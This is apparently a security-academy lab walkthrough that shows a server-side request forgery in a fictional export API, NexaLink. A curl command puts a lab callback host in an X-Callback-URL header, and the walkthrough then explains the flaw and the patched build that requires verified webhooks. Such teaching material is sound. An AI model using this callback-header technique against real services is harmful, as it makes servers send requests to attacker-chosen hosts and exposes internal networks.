# REST-03 · Tell me when it's done

## Goal

Get the export service to call a callback host of your own. Queued exports can notify a URL when they finish.

## Steps

1. Open http://127.0.0.1:9080 and sign in as `maya.chen` (password `NexaLink!2026`). Under
   **Settings → API keys**, create a key and copy it.
2. Read the API description at http://127.0.0.1:9080/api/v2/openapi.json (or **Developers**). `POST /api/v2/exports`
   takes a JSON body with `collection_id`, and a header parameter, `X-Callback-URL`: "URL that receives a POST when
   the export is ready".
3. Open the training dashboard at http://127.0.0.1:9090 → **Callbacks**. Every name under `cb.oast.test` is
   yours: requests and DNS queries for it are logged there. Pick one, for example `rest03.cb.oast.test`.
4. Queue an export with the header:

   ```
   curl -s -X POST http://127.0.0.1:9080/api/v2/exports \
     -H "Authorization: Bearer $KEY" -H "Content-Type: application/json" \
     -H "X-Callback-URL: http://rest03.cb.oast.test/exports/ready" \
     -d '{"collection_id": 1, "format": "pdf"}'
   ```

   NexaLink answers `202` with the export's `id` and `status_url`.
5. A few seconds later, `GET /api/v2/exports/<id>` shows `"status": "ready"` and a `callback` block, and the
   **Callbacks** page shows a `POST /exports/ready` from the export service, with an `export.completed` JSON body.
   The academy marks the lab solved.

## Why it works

`api.exports.callback` renders the export, then posts the notification with `requests.post(url)` to whatever the
header named. Nothing ties the destination to the workspace, so any caller can make the export service send a
request to any address it can reach: here a host you control, which proves the server-side request out of band.

## In the patched build

A destination taken from a request header is used only if the workspace registered and verified it as an
endpoint (R9: the **Integrations → Webhooks** endpoints with a completed verification), and even then the
notification goes through `safe_fetch` with the destination policy. Your callback host is not registered, so the
job is refused before any request, the export ends as failed with "We couldn't fetch that URL.", nothing reaches
the callback listener, and the academy records the attempt as *blocked*. Exports without the header work as before.
